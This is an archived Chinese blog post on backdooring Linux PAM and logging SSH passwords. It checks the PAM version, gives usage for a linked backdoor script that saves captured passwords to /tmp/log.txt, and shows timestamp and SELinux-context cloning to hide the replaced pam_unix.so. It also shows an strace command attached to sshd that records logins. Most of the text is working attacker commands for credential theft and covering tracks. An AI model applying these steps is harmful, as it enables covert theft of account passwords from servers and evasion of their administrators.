---
title: ⑨BIE » 一般路过PAM后门 / SSH密码记录
author: 9bie
blog_name: ⑨BIE
blog_url: https://9bie.org/
source_url: https://9bie.org/index.php/archives/742
published_at: '2027-01-02'
archived_at: '2027-01-02'
category: 99-uncategorized
tags: []
summary: 直接开始原理很多咱也不多说了，主要聊聊版本查询的问题。中文搜索直接搜索关于pam版本信息的，大部分都是关于pam后门，内容几乎千篇一律，少部分是讲解PAM作用的。rpm -qa |grep pa...
license: 版权归原作者所有
content_hash: sha256:0b667780b5a94cc51a8442936a7718b31e474dfacc73d6c6af0bb3e7cffd9e2c
---

> **原文标题**：⑨BIE » 一般路过PAM后门 / SSH密码记录
> **作者 / 博客**：9bie（[⑨BIE](https://9bie.org/)）
> **原文链接**：<https://9bie.org/index.php/archives/742>
> **发布日期**：2027-01-02 ｜ **归档日期**：2027-01-02
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

# 直接开始

原理很多咱也不多说了，主要聊聊版本查询的问题。
中文搜索直接搜索关于pam版本信息的，大部分都是关于pam后门，内容几乎千篇一律，少部分是讲解PAM作用的。

```
rpm -qa |grep pam
```

然后debian系的下运行这个命令很大概率回会啥也不返回。这时候我们就应该用

```
dpkg -l | grep pam
```

这样子就行了

![QQ截图20210204235236.png](./images/01.webp)

# 推荐一个脚本

[Linux-PAM-BACKDOOR](https://github.com/9bie/linux-pam-backdoor)

脚本使用方法就是

```
./backdoor.sh -m save -v 1.3.0 -o /tmp/log.txt
```

其中o为密码保存路径

之后就是克隆时间了

```
touch pam_unix.so -r pam_unix.so.src
ls -Z pam_unix.so.src
chcon –reference=pam_unix.so.src pam_unix.so
```

# 另外一种方案

如果只是为了记录密码

昨晚还从九世那学来一种新的

```bash
pid=ps -elf | grep "sshd -D" | grep -v grep | awk '{print $4}'
screen strace -f -p $pid -o /tmp/test.log -e trace=read,write -s 2048 &
```

![photo_2021-02-06_18-24-01.jpg](./images/02.webp)
